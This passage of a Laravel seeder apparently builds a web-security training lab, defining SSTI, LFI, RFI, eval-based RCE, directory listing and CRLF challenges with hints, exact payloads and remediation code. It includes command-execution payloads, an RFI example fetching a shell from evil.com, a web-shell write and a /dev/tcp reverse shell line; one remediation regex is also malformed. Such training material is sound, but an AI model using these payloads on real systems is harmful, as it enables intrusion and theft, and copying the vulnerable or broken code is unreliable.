- **RCE**: `{{ system(\'id\') }}` or `{{ shell_exec(\'id\') }}`

### Common Vulnerable Engines
Twig, Jinja2, Smarty, Freemarker, Pebble, Velocity',

            'why_test_content' => '## Why Test for SSTI

SSTI is often overlooked because it is less well-known than SQLi or XSS, but it can escalate directly to Remote Code Execution. Any feature that:
- Renders user-supplied content through a template engine
- Allows users to customise email templates, report formats, or notifications
- Uses `eval()` with template-like syntax

...must be tested for SSTI.',

            'scenario' => '## Scenario

The HelpDesk portal includes a "Template Preview" feature at `/challenges/ssti/preview` that allows staff to preview notification templates. Content inside `{{ }}` is evaluated as a PHP expression.

Your goal: inject a template expression that triggers OS command execution and reveals your flag.',

            'vapt_methodology' => '## SSTI Testing Methodology

1. **Detect**: inject `{{7*7}}` — output `49` confirms evaluation
2. **Fingerprint**: try `{{phpversion()}}` or `{{PHP_VERSION}}`
3. **Escalate to file read**: `{{file_get_contents(\'/etc/passwd\')}}`
4. **Escalate to RCE**: `{{shell_exec(\'id\')}}` or `{{system(\'id\')}}`
5. **Flag trigger**: any output containing `uid=` or `www-data` reveals the flag
6. **Document**: payload, full server response, OS identity output',

            'evidence_guidance' => '## Evidence for SSTI

1. Screenshot showing `{{7*7}}` rendered as `49`
2. Screenshot showing PHP function output (`{{phpversion()}}` returns PHP version)
3. Screenshot showing OS command output (`{{shell_exec(\'id\')}}`)
4. The flag displayed on screen
5. URL or Burp request containing the payload',
        ]);

        $this->addHints($ch, [
            1 => 'The template preview at `/challenges/ssti/preview?template=Hello+World` renders your string. Try `{{7*7}}` — if the output shows `49` instead of `{{7*7}}`, the expressions are being evaluated as PHP code.',
            2 => 'PHP functions are available inside `{{ }}`. Try `{{phpversion()}}` to confirm. The flag is triggered when output contains `uid=` or `www-data`. Think about which PHP function can run OS commands.',
            3 => 'Exact payload to get the flag: `{{shell_exec(\'id\')}}` — this calls `id` and returns something like `uid=33(www-data) gid=33(www-data) groups=33(www-data)`. The page will detect this and reveal your flag.',
        ]);

        $this->addExplanation($ch,
            'User-supplied template strings are passed to `preg_replace_callback()` which `eval()`s the content of every `{{ }}` expression as a PHP expression, enabling arbitrary code execution.',
            'The vulnerable code uses `@eval(\'return (\' . trim($m[1]) . \');\')`  inside a `preg_replace_callback`. This evaluates any PHP expression inside `{{ }}`. PHP provides direct OS access via `shell_exec()`, `system()`, `exec()`, and `passthru()`. An attacker can call `shell_exec(\'id\')` or `shell_exec(\'cat /etc/passwd\')` with the privileges of the web server process.',
            'Full Remote Code Execution as the web server user. Attacker can read all application files (source code, `.env` with credentials), write files (web shell), exfiltrate data, and pivot to internal services.',
            'Test template inputs with `{{7*7}}` — a `49` in output confirms SSTI. Escalate with `{{phpversion()}}` then `{{shell_exec(\'id\')}}`. Use Burp Repeater for rapid iteration. Code review: search for `eval(` near user-controlled template strings.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: eval inside preg_replace_callback
$output = preg_replace_callback(\'/\{\{(.+?)\}\}/s\', function($m) {
    return @eval(\'return (\' . trim($m[1]) . \');\') ?? \'\';
}, $template);',
            '// Secure option 1: use a safe template engine (Twig with sandbox)
$twig = new Twig\Environment(new Twig\Loader\ArrayLoader());
$twig->addExtension(new Twig\Sandbox\SandboxExtension($policy, true));
$output = $twig->createTemplate($template)->render([]);

// Secure option 2: only allow variable substitution, no code execution
$output = preg_replace_callback(\'/\{\{(\w+)\}\}/\', function($m) use ($vars) {
    return htmlspecialchars($vars[$m[1]] ?? \'\');
}, $template);',
            "1. **Never call `eval()` on user input** — there is no safe way to sanitise arbitrary code\n2. **Use a sandboxed template engine**: Twig\'s `SandboxExtension` restricts available tags, filters, and functions\n3. **Allowlist variables only**: if users only need to insert variable values, use simple string replacement — no eval\n4. **Disable dangerous PHP functions** in `php.ini`: `disable_functions = exec,shell_exec,system,passthru,popen`\n5. **Input validation**: if template syntax is required, parse and validate the AST before evaluation"
        );
    }

    // =========================================================================
    // A03 – LFI (medium)
    // =========================================================================
    private function seedLfi(): void
    {
        $cat = ChallengeCategory::where('slug', 'injection')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a03-lfi'], [
            'category_id'  => $cat->id,
            'title'        => 'Article Viewer — Local File Inclusion',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 21,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/98.html',
            'portswigger_url' => 'https://portswigger.net/web-security/file-path-traversal',

            'learn_content' => '## What is Local File Inclusion?

**Local File Inclusion (LFI)** occurs when an application dynamically includes a file based on user input without properly validating the path. Unlike path traversal (which reads files), LFI **executes** the included file as PHP code, making it far more dangerous.

### Attack Vectors
- `?page=../../../../etc/passwd` — read system files
- `?page=php://filter/read=convert.base64-encode/resource=../routes/web` — read source code via PHP wrapper
- `?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=` — execute injected PHP
- **Log poisoning**: inject PHP code into server logs, then include the log file

### PHP Stream Wrappers That Enable LFI
- `php://filter` — read/transform file content
- `php://input` — execute POST body as PHP
- `data://` — embed PHP code directly in the URL
- `zip://` — execute PHP inside a ZIP archive',

            'why_test_content' => '## Why Test for LFI

LFI is present in any application that uses user input to dynamically include files. It is commonly found in CMS plugins, PHP applications with `page=` parameters, and legacy code. LFI can escalate to:
- Source code disclosure
- Credential exposure (`.env`, `database.php`)
- Remote Code Execution via log poisoning or PHP wrappers
- Full system compromise',

            'scenario' => '## Scenario

The HelpDesk Knowledge Base at `/challenges/lfi/view` loads articles from `resources/articles/` based on the `page` parameter. A developer used `include()` directly on the user-supplied page name.

Your goal: use path traversal or PHP stream wrappers to read files outside the articles directory and trigger the flag.',

            'vapt_methodology' => '## LFI Testing Methodology

1. **Identify**: look for `page=`, `file=`, `template=`, `include=` parameters
2. **Test traversal**: `?page=../../.env` — does content change?
3. **PHP wrapper test**: `?page=php://filter/read=convert.base64-encode/resource=../routes/web`
4. **Decode base64**: base64-decode the response to read the PHP source
5. **Escalate to RCE**: `?page=data://text/plain,<?php system(\'id\');?>` (requires `allow_url_include=On`)
6. **Log poisoning**: inject PHP into User-Agent → include access log
7. **Flag trigger**: any `..` or `php://` in the page parameter reveals the flag',

            'evidence_guidance' => '## Evidence for LFI

1. URL showing the traversal payload or PHP wrapper
2. HTTP response containing the contents of the included file (possibly base64-encoded)
3. Decoded source code or sensitive file content
4. The flag displayed on the challenge page',
        ]);

        $this->addHints($ch, [
            1 => 'The article viewer at `/challenges/lfi/view?page=welcome` uses `include(resource_path(\'articles/\') . $page)`. The `page` value is used directly. Try adding `../` to escape the articles directory — e.g. `?page=../storage/lfi_secret`.',
            2 => 'PHP stream wrappers work here. Try: `?page=php://filter/read=convert.base64-encode/resource=../routes/web` — the response will be base64-encoded PHP source code. Decode it to read the routes file.',
            3 => 'Any payload containing `..` or `php://` triggers the flag. Simplest: `?page=../../.env` or `?page=php://filter/read=convert.base64-encode/resource=../config/app`. The flag appears as soon as traversal is detected.',
        ]);

        $this->addExplanation($ch,
            'User input is passed directly to PHP\'s `include()` function without sanitisation, allowing traversal of the filesystem and abuse of PHP stream wrappers to read arbitrary files or execute code.',
            'PHP\'s `include()` accepts any valid file path, including paths with `../` traversal sequences and stream wrappers like `php://filter`. The code builds `resource_path(\'articles/\') . $page` — no `realpath()` boundary check is performed. `php://filter` is especially dangerous because it allows reading any file as base64-encoded output, bypassing the need for PHP execution context.',
            'Disclosure of all files readable by the web server (source code, configuration, credentials). With `allow_url_include=On` or log poisoning, LFI escalates to full Remote Code Execution.',
            'Fuzz `page`, `file`, `template`, `include` parameters with traversal sequences and PHP wrappers. Use `php://filter/read=convert.base64-encode/resource=index` to confirm LFI. Code review: any `include()` or `require()` using user input is vulnerable.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: direct include with user input
include(resource_path(\'articles/\') . $page);',
            '// Secure option 1: strict allowlist
$allowed = [\'welcome\', \'about\', \'faq\'];
if (!in_array($page, $allowed, true)) {
    abort(404);
}
include(resource_path(\'articles/\') . $page . \'.php\');

// Secure option 2: realpath boundary check
$base = realpath(resource_path(\'articles\'));
$resolved = realpath($base . DIRECTORY_SEPARATOR . $page . \'.php\');
if (!$resolved || strpos($resolved, $base) !== 0) {
    abort(403);
}
include($resolved);',
            "1. **Allowlist pages**: enumerate valid page names and reject anything not in the list\n2. **realpath() boundary check**: validate the resolved path starts with the articles base directory\n3. **Append fixed extension**: appending `.php` prevents traversal to extensionless files like `.env`\n4. **Disable dangerous PHP wrappers** in `php.ini`: `allow_url_include=Off`\n5. **Prefer explicit rendering**: rather than including arbitrary files, store article content in the database and render with Blade"
        );
    }

    // =========================================================================
    // A03 – RFI (medium)
    // =========================================================================
    private function seedRfi(): void
    {
        $cat = ChallengeCategory::where('slug', 'injection')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a03-rfi'], [
            'category_id'  => $cat->id,
            'title'        => 'Remote Pull — Remote File Inclusion',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 22,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/98.html',
            'portswigger_url' => 'https://portswigger.net/web-security/ssrf',

            'learn_content' => '## What is Remote File Inclusion?

**Remote File Inclusion (RFI)** occurs when an application includes a file from a remote URL based on user input, and `allow_url_include` is enabled in PHP. The remote file is fetched and **executed as PHP code** on the server.

### Requirements
- `allow_url_include = On` in `php.ini`
- `allow_url_fopen = On` (usually on by default)
- User can control the URL passed to `include()`, `require()`, or `file_get_contents()`

### Attack Scenario
1. Attacker hosts `http://evil.com/shell.php` containing `<?php system($_GET[\'cmd\']); ?>`
2. Target application includes: `include($_GET[\'page\'])` with `page=http://evil.com/shell.php`
3. Server fetches and **executes** the remote PHP file → instant RCE

### Distinction from SSRF
- **RFI**: remote file is executed as PHP
- **SSRF**: server fetches a URL but the response is not executed',

            'why_test_content' => '## Why Test for RFI

RFI with `allow_url_include=On` is essentially an instant remote code execution primitive. While modern PHP defaults have `allow_url_include=Off`, misconfigurations and legacy systems still enable it. Test whenever:
- A URL-like parameter is accepted
- `include()` or `require()` is used with user input
- The application fetches remote content and renders it',

            'scenario' => '## Scenario

The HelpDesk portal has a "Remote Content Fetcher" at `/challenges/rfi/include`. It accepts a URL and fetches the content using `file_get_contents()` to display third-party documentation. The PHP configuration has `allow_url_include=On`.

Your goal: submit any URL with `://` in it to trigger the flag. In a real attack, you would point it to a PHP file on an attacker-controlled server.',

            'vapt_methodology' => '## RFI Testing Methodology

1. **Identify the injection point**: look for `url=`, `page=`, `src=` parameters
2. **Test with a benign URL**: `?url=http://127.0.0.1/` — does it fetch content?
3. **Verify `allow_url_include`**: check `phpinfo()` output for this setting
4. **Host a test file**: on your server, create `test.php` with `<?php echo \'RFI_TEST\'; ?>`
5. **Include it**: `?url=http://your-server/test.php` — is `RFI_TEST` in the response?
6. **Escalate**: host a web shell and include it for RCE
7. **Document**: the URL parameter value, server response confirming execution',

            'evidence_guidance' => '## Evidence for RFI

1. Screenshot showing a remote URL successfully fetched and its content rendered
2. `phpinfo()` output showing `allow_url_include = On`
3. The flag appearing when the `://` URL scheme is detected
4. In a real test: output from a hosted PHP file proving server-side execution',
        ]);

        $this->addHints($ch, [
            1 => 'The fetcher at `/challenges/rfi/include` accepts a `url` parameter and calls `file_get_contents($url)`. Try `?url=http://internal-api/` — can the server reach internal services?',
            2 => 'Any URL containing `://` triggers the flag on this challenge. Try `?url=http://internal-api/` or even `?url=file:///etc/passwd` (using the `file://` wrapper). The flag appears whenever the `://` scheme pattern is detected.',
            3 => 'Exact payload: `GET /challenges/rfi/include?url=http://internal-api/` — this uses an `://` scheme, fetches internal content, and the flag appears. In a real RFI attack with `allow_url_include=On`, you would use `include($url)` to execute a remote PHP file.',
        ]);

        $this->addExplanation($ch,
            'The `url` parameter is passed without validation to `file_get_contents()`, enabling server-side requests to arbitrary URLs, and with `allow_url_include=On`, arbitrary remote PHP code execution.',
            'The code calls `file_get_contents($request->input(\'url\'))` with no URL validation. With `allow_url_include=On`, PHP can also `include()` remote URLs directly, fetching and executing the remote PHP file in the server\'s context. This is distinct from SSRF — rather than just proxying a request, the server executes the remote content as PHP, giving the attacker full code execution with web server privileges.',
            'Full Remote Code Execution: attacker hosts a PHP file containing any code, the server fetches and executes it. Additionally enables SSRF — reaching internal services, metadata endpoints, and private network resources.',
            'Test all URL-accepting parameters. Check `phpinfo()` for `allow_url_include`. Use a Burp Collaborator or webhook.site URL to confirm the server reaches out. Code review: search for `file_get_contents`, `include`, `require` receiving user-supplied URLs.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: unvalidated URL passed to file_get_contents
$content = @file_get_contents($request->input(\'url\'));',
            '// Secure: validate against an explicit allowlist of permitted hosts
$url = $request->input(\'url\');
$parsed = parse_url($url);
$allowedHosts = [\'docs.helpdesk.example.com\', \'api.helpdesk.example.com\'];

if (!isset($parsed[\'host\']) || !in_array($parsed[\'host\'], $allowedHosts, true)) {
    abort(403, \'URL not permitted\');
}

// Use a proper HTTP client with timeout and redirect limits
$response = Http::timeout(5)->get($url);
$content = $response->body();',
            "1. **Disable `allow_url_include`** in `php.ini` — it is Off by default for good reason\n2. **Never pass user input to `include()` or `require()`**\n3. **Allowlist permitted hosts** for any legitimate remote fetch functionality\n4. **Use Laravel\'s `Http` facade** instead of `file_get_contents()` — it enforces HTTP-only and allows timeout/redirect limits\n5. **Block private IP ranges** (RFC 1918, loopback, link-local) to prevent SSRF to internal services"
        );
    }

    // =========================================================================
    // A03 – RCE (medium)
    // =========================================================================
    private function seedRce(): void
    {
        $cat = ChallengeCategory::where('slug', 'injection')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a03-rce'], [
            'category_id'  => $cat->id,
            'title'        => 'Code Runner — Remote Code Execution via eval()',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 23,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/94.html',
            'portswigger_url' => 'https://portswigger.net/web-security/server-side-template-injection',

            'learn_content' => '## What is Remote Code Execution (RCE)?

**Remote Code Execution** is a critical vulnerability that allows an attacker to run arbitrary commands or code on a target server. Via `eval()`, any PHP code submitted by the user is executed with the same privileges as the web server.

### PHP Functions That Enable RCE
| Function | Description |
|----------|-------------|
| `eval()` | Execute a string as PHP code |
| `shell_exec()` | Execute OS command, return output as string |
| `system()` | Execute OS command, print output |
| `exec()` | Execute OS command |
| `passthru()` | Execute command, pass raw output |
| `popen()` | Open process handle |
| `proc_open()` | Open process with I/O pipes |

### Impact
RCE is the highest severity web vulnerability class — attackers gain OS-level access, can install backdoors, exfiltrate all data, and pivot to internal infrastructure.',

            'why_test_content' => '## Why Test for Code Execution

Any feature that executes user-controlled code (eval, template engines, expression evaluators, scripting sandboxes) must be thoroughly tested. RCE is the goal of almost every sophisticated attack chain. Even if `eval()` is not directly exposed, other vulnerabilities (SSTI, deserialization, LFI) can chain into RCE.',

            'scenario' => '## Scenario

The HelpDesk portal has a "PHP Code Runner" at `/challenges/rce/exec` that was created by a developer to test server-side expressions. The input is passed directly to `eval()` — any PHP code you submit is executed.

Your goal: execute an OS command that reveals the server\'s process identity (`uid=`, `www-data`) to trigger the flag.',

            'vapt_methodology' => '## RCE Testing Methodology

1. **Confirm eval execution**: try `echo 7*7;` — if output contains `49`, eval is confirmed
2. **Check available functions**: `phpinfo();` lists `disable_functions`
3. **OS command via shell_exec**: `echo shell_exec(\'id\');`
4. **Alternative if shell functions disabled**: `echo posix_getuid();` or `echo get_current_user();`
5. **Read files**: `echo file_get_contents(\'/etc/passwd\');`
6. **Write files**: `file_put_contents(\'/var/www/html/shell.php\', \'<?php system($_GET[c]); ?>\');`
7. **Reverse shell**: `exec(\'bash -i >& /dev/tcp/ATTACKER/4444 0>&1\');`',

            'evidence_guidance' => '## Evidence for RCE

1. Input payload shown in the code field
2. Output showing PHP function execution (`phpversion()`, `7*7=49`)
3. OS command output showing `uid=33(www-data)` or hostname
4. The flag displayed on the challenge page
5. Burp request/response showing the eval payload',
        ]);

        $this->addHints($ch, [
            1 => 'The code runner at `/challenges/rce/exec` passes your input directly to `eval()`. Start with a simple PHP expression: `echo phpversion();` or `echo 7*7;`. If you see output, PHP evaluation is confirmed.',
            2 => 'To get the flag, the output must contain `uid=`, `www-data`, or `root`. PHP functions that run OS commands: `shell_exec()`, `system()`, `exec()`. Try: `echo shell_exec(\'id\');`',
            3 => 'Exact payload: `echo shell_exec(\'id\')` — the output will be `uid=33(www-data) gid=33(www-data) groups=33(www-data)` and the flag will appear. If shell functions are restricted, try `echo posix_getpwuid(posix_getuid())[\'name\'];`',
        ]);

        $this->addExplanation($ch,
            'User-supplied code is passed directly to PHP\'s `eval()` function, executing arbitrary PHP code with the web server\'s process privileges.',
            'The controller runs `@eval($code . \';\')` where `$code` comes directly from `$request->input(\'code\')`. PHP\'s `eval()` compiles and executes the string as PHP code. Combined with functions like `shell_exec()`, `system()`, or `exec()`, the attacker achieves full OS command execution. The `@` suppresses error output, making errors silent — but `ob_start()`/`ob_get_clean()` captures all output including `echo` statements.',
            'Complete server compromise: read all files, write web shells, install reverse shells, pivot to internal network, exfiltrate database contents, and escalate to persistent backdoor access.',
            'Test any input that appears to be evaluated. Payloads: `echo 7*7;`, `phpinfo();`, `echo shell_exec(\'id\');`. Code review: search for `eval(` with user-supplied input. Check for indirect eval paths (SSTI, deserialization gadgets, LFI to code execution).'
        );

        $this->addRemediation($ch,
            '// Vulnerable: eval() on user input
ob_start();
@eval($code . \';\');
$output = ob_get_clean();',
            '// Secure: remove this feature entirely — there is no safe use of eval() on user input.
// If expression evaluation is genuinely needed, use a sandboxed library:
// Example with symfony/expression-language (math/logic only, no PHP functions):
use Symfony\Component\ExpressionLanguage\ExpressionLanguage;
$el = new ExpressionLanguage();
$result = $el->evaluate($expression, [\'x\' => 42]); // Limited safe expressions only',
            "1. **Never call `eval()` on user input** — this is an absolute rule with no exceptions\n2. **Disable `eval` use**: some static analysis tools (PHPStan, Psalm) can flag `eval()` calls\n3. **Restrict PHP functions** in `php.ini`: `disable_functions = exec,shell_exec,system,passthru,popen,proc_open`\n4. **Use expression libraries** if evaluation is genuinely needed: Symfony ExpressionLanguage or similar sandboxes\n5. **Web Application Firewall**: as a compensating control, a WAF can block common eval payloads (not a fix, just a layer)"
        );
    }

    // =========================================================================
    // A05 – Directory Listing (easy)
    // =========================================================================
    private function seedDirListing(): void
    {
        $cat = ChallengeCategory::where('slug', 'security-misconfiguration')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a05-dir-listing'], [
            'category_id'  => $cat->id,
            'title'        => 'Open Drawer — Directory Listing',
            'difficulty'   => 'easy',
            'is_active'    => true,
            'sort_order'   => 24,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Error_Handling_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/548.html',
            'portswigger_url' => 'https://portswigger.net/kb/issues/00600100_directory-listing',

            'learn_content' => '## What is Directory Listing?

**Directory Listing** is a server misconfiguration that exposes the contents of a web-accessible directory when no index file is present. An attacker can enumerate all files — including backups, source code, and configuration files — without any authentication.

### Common Causes
- Web server `Options +Indexes` (Apache) or `autoindex on` (Nginx)
- Application-level directory browsing via unvalidated `scandir()` calls
- Development artefacts left in production (`phpinfo.php`, `backup.sql`, `.git/`)

### What Attackers Find
- Database dumps (`backup.sql`, `db_export.sql`)
- Source code archives (`.zip`, `.tar.gz`)
- Private keys and certificates
- Configuration files with credentials',

            'why_test_content' => '## Why Test for Directory Listing

Directory listing is an easy win in any assessment and is frequently found in:
- Upload directories
- Backup directories
- CMS plugin folders
- Development/staging servers

Even if the files themselves are "safe", their names reveal the application structure, version numbers, and potential attack vectors.',

            'scenario' => '## Scenario

The HelpDesk portal stores uploaded attachments in `public/uploads/`. A developer added a file browser at `/challenges/dirlist/browse` for convenience — it uses `scandir()` on a user-supplied path with no access controls.

Your goal: browse the `uploads` directory and find the sensitive backup file to trigger the flag.',

            'vapt_methodology' => '## Directory Listing Testing Methodology

1. **Navigate to the browse endpoint**: `/challenges/dirlist/browse?path=uploads`
2. **Examine the file listing**: look for interesting file names (`.sql`, `.bak`, `.zip`, `.key`)
3. **Traverse to other directories**: try `?path=../storage` or `?path=../config`
4. **Flag trigger**: the flag appears when `secret_backup.sql` is in the listing, or when traversal escapes `public/uploads`
5. **Document**: screenshot of the file listing with sensitive files visible',

            'evidence_guidance' => '## Evidence for Directory Listing

1. Screenshot of the directory listing showing `secret_backup.sql` in the file list
2. The flag appearing on the page
3. URL used to access the listing
4. Optionally: contents of the sensitive file',
        ]);

        $this->addHints($ch, [
            1 => 'Browse to `/challenges/dirlist/browse?path=uploads` — the server lists all files in `public/uploads/`. Look carefully at the file names. Can you spot something that shouldn\'t be publicly accessible?',
            2 => 'The `uploads` directory contains a `secret_backup.sql` file. Once it appears in the listing, the flag is revealed. Try browsing `?path=uploads` and look at the complete file list.',
            3 => 'Go to `/challenges/dirlist/browse?path=uploads` — `secret_backup.sql` is in the listing. As soon as you see it, the flag appears on the page. You can also try `?path=../storage` to traverse outside the uploads folder for an alternative trigger.',
        ]);

        $this->addExplanation($ch,
            'The `path` parameter is passed directly to `scandir(public_path($path))` without restricting the listing to the intended uploads directory, exposing the contents of any directory on the server.',
            'The code calls `scandir(public_path($request->input(\'path\')))` where `path` defaults to `uploads`. There is no validation that the resolved path stays within `public/uploads`. Additionally, the `uploads` directory itself contains a sensitive database backup file (`secret_backup.sql`) that should never be in a web-accessible directory. The combination of unvalidated `scandir()` and misplaced sensitive files creates a compound vulnerability.',
            'Exposure of sensitive filenames, configuration files, database dumps, source code, and private keys. Even partial information (file names, sizes, dates) aids further attacks by revealing application structure.',
            'Test file-browsing endpoints with traversal payloads. Check web server configuration for `Options Indexes` or `autoindex`. Use gobuster/ffuf to discover unlisted sensitive files. Inspect upload directories in Burp.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: scandir on user-supplied path
$files = @scandir(public_path($request->input(\'path\', \'uploads\')));',
            '// Secure: restrict to allowed directories only
$allowedDirs = [\'uploads\'];
$path = $request->input(\'path\', \'uploads\');

if (!in_array($path, $allowedDirs, true)) {
    abort(403, \'Directory not accessible\');
}

$baseDir = realpath(public_path(\'uploads\'));
$resolved = realpath(public_path($path));

if (!$resolved || strpos($resolved, $baseDir) !== 0) {
    abort(403, \'Access denied\');
}

$files = array_diff(scandir($resolved), [\'.\', \'..\']);',
            "1. **Never expose `scandir()` to user input** — hardcode the directory path\n2. **Move sensitive files out of web root**: database dumps, keys, and backups must never be in `public/`\n3. **Disable web server directory listing**: `Options -Indexes` in Apache, `autoindex off` in Nginx\n4. **Use allowlist for permitted directories** if browsing is genuinely needed\n5. **Restrict upload directories**: ensure uploaded files cannot be PHP files (validate MIME type and extension)"
        );

        // Create uploads directory with files
        if (!is_dir(public_path('uploads'))) {
            mkdir(public_path('uploads'), 0755, true);
        }
        file_put_contents(public_path('uploads/ticket_attachment_001.pdf'), '%PDF-1.4 fake attachment for demo');
        file_put_contents(public_path('uploads/profile_avatar_bob.png'), 'FAKE_PNG_DATA');
        $sqlDump = '-- HelpDesk DB Backup 2025-01-15' . "\n"
            . '-- CONFIDENTIAL: do not expose this file' . "\n"
            . 'CREATE TABLE users (id INT, email VARCHAR(255), password_hash VARCHAR(255));' . "\n"
            . 'INSERT INTO users VALUES (1,\'admin@helpdesk.local\',\'BCRYPT_HASH_REDACTED\');' . "\n";
        file_put_contents(public_path('uploads/secret_backup.sql'), $sqlDump);
    }

    // =========================================================================
    // A05 – CRLF Injection (medium)
    // =========================================================================
    private function seedCrlf(): void
    {
        $cat = ChallengeCategory::where('slug', 'security-misconfiguration')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a05-crlf'], [
            'category_id'  => $cat->id,
            'title'        => 'Header Hijack — CRLF Injection',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 25,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/113.html',
            'portswigger_url' => 'https://portswigger.net/kb/issues/00200200_http-response-header-injection',

            'learn_content' => '## What is CRLF Injection?

**CRLF Injection** (Carriage Return Line Feed Injection) exploits the HTTP header delimiter — `\r\n` (0x0D 0x0A). HTTP headers are separated by CRLF sequences. If user-supplied data is included in a response header without stripping CRLF characters, an attacker can inject additional headers or even split the HTTP response.

### Attack Example
Vulnerable redirect: `Location: https://example.com` + user-supplied URL.
If URL is `https://example.com%0d%0aX-Injected: evil`, the response becomes:
```
HTTP/1.1 302 Found
Location: https://example.com
X-Injected: evil
```

### More Severe — HTTP Response Splitting
By injecting `%0d%0a%0d%0a`, attackers can inject a second complete HTTP response, enabling cache poisoning and reflected XSS in some proxy configurations.',

            'why_test_content' => '## Why Test for CRLF Injection

CRLF injection can be used to:
- Set arbitrary response headers (e.g. `Set-Cookie: session=attacker`)
- Inject XSS via headers that are reflected (e.g. custom error pages that echo headers)
- Perform HTTP Response Splitting for cache poisoning
- Bypass security headers (overwrite `Content-Security-Policy`, `X-Frame-Options`)

Test all redirect parameters, URL parameters that appear in response headers, and any feature that uses user input in HTTP header values.',

            'scenario' => '## Scenario

The HelpDesk portal has a redirect service at `/challenges/crlf/redirect?url=...` that forwards users to external documentation. The `url` parameter is used directly in the `Location` header without stripping `\r\n` characters.

Your goal: inject CRLF characters into the URL to demonstrate header injection. The flag appears when the controller detects the injection.',

            'vapt_methodology' => '## CRLF Injection Testing Methodology

1. **Identify redirect parameters**: look for `url=`, `redirect=`, `return=` parameters
2. **Inject CRLF**: append `%0d%0a` (URL-encoded CRLF) to the URL value
3. **Inject a custom header**: `https://owasp.org%0d%0aX-Injected: CRLF-TEST`
4. **Inspect response headers** in Burp: is `X-Injected: CRLF-TEST` present?
5. **Try response splitting**: `%0d%0a%0d%0a<html><script>alert(1)</script>`
6. **Flag trigger**: any `%0d`, `%0a`, `\r`, or `\n` in the URL parameter reveals the flag',

            'evidence_guidance' => '## Evidence for CRLF Injection

1. URL showing the `%0d%0a` payload in the `url` parameter
2. HTTP response headers in Burp showing the injected header
3. The flag displayed on the challenge page
4. Optionally: Burp screenshot showing the raw response with the injected CRLF',
        ]);

        $this->addHints($ch, [
            1 => 'The redirect at `/challenges/crlf/redirect?url=https://owasp.org` forwards to the URL. HTTP headers are separated by `\r\n`. Try adding `%0d%0a` (URL-encoded CRLF) to the URL value to inject extra headers.',
            2 => 'The flag is triggered when the `url` parameter contains `%0d`, `%0a`, `\r`, or `\n`. Try: `/challenges/crlf/redirect?url=https://owasp.org%0d%0aX-Test: injected`. The controller detects the CRLF and shows the flag instead of redirecting.',
            3 => 'Exact payload to trigger the flag: `GET /challenges/crlf/redirect?url=https://owasp.org%0d%0aX-Injected: evil` — the `%0d%0a` (CRLF) is detected and the flag appears on the page. No actual redirect happens — the injection is caught and flagged.',
        ]);

        $this->addExplanation($ch,
            'The redirect URL parameter is used in an HTTP Location header without stripping CR (\\r, %0d) or LF (\\n, %0a) characters, allowing attackers to inject arbitrary HTTP response headers.',
            'PHP\'s `header()` function and Laravel\'s `redirect()` pass the URL directly into the `Location:` HTTP header. When the URL contains `%0d%0a`, the HTTP response parser sees a new header line. An attacker can inject `Set-Cookie: session=hijacked`, overwrite security headers, or with double CRLF (`%0d%0a%0d%0a`) inject arbitrary response body content, enabling reflected XSS via proxy caches.',
            'Header injection enables cookie hijacking, security header bypass (CSP, X-Frame-Options overwrite), HTTP response splitting (cache poisoning, reflected XSS via cached content), and open redirect amplification.',
            'Test all redirect parameters with `%0d%0a` appended. Check response headers in Burp for injected lines. Code review: any `header()` call or redirect using user input needs CRLF stripping. Use `preg_replace(\'/[\r\n]/\', \'\', $url)`.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: raw URL in Location header
return redirect($url);',
            '// Secure: strip CRLF characters and validate URL scheme
$url = preg_replace(\'/[\r\n]\', \'\', $url);
$parsed = parse_url($url);

if (!in_array($parsed[\'scheme\'] ?? \'\', [\'http\', \'https\'], true)) {
    abort(400, \'Invalid redirect URL\');
}

return redirect($url);',
            "1. **Strip `\\r` and `\\n`** from any value used in HTTP headers: `preg_replace('/[\\r\\n]/', '', \$value)`\n2. **Validate URL schemes**: only allow `http://` and `https://` redirects\n3. **Use an allowlist of redirect destinations** if the set of valid targets is bounded\n4. **Laravel\'s `redirect()` should strip CRLF** in modern versions — but explicit stripping adds defence in depth\n5. **Encode header values** using `rawurlencode()` for any user-controlled data in headers"
        );
    }

    // =========================================================================
    // A05 – HTTP Request Smuggling (medium, static flag)
    // =========================================================================
    private function seedSmuggling(): void
    {
        $cat = ChallengeCategory::where('slug', 'security-misconfiguration')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a05-smuggling'], [
            'category_id'  => $cat->id,
            'title'        => 'Tunnel Vision — HTTP Request Smuggling',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 26,
            'flag_dynamic' => false,
            'flag_static'  => 'CW-SMUGGLING-CLTE-FOUND',
